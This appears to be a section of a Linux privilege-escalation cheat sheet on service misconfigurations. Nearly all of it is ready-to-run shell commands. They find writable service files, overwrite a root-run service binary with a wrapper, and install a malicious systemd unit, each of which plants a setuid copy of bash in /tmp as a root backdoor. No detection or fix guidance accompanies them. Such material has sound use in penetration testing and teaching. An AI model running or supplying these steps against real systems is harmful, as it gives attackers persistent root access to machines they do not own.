# Service Misconfigurations

Writable service files or binaries referenced by services running as root create escalation opportunities.

```bash
# Find writable service files
find /etc/systemd/system/ /lib/systemd/system/ /etc/init.d/ -writable -type f 2>/dev/null

# Overwrite a writable service binary
cp /path/to/service_binary /path/to/service_binary.bak
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash\n/path/to/service_binary.bak "$@"' > /path/to/service_binary
chmod +x /path/to/service_binary

# Create a malicious systemd service (if you can write to the service directory)
cat << 'EOF' > /etc/systemd/system/escalate.service
[Unit]
Description=Escalation
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash'
[Install]
WantedBy=multi-user.target
EOF
systemctl daemon-reload && systemctl start escalate.service
```

---
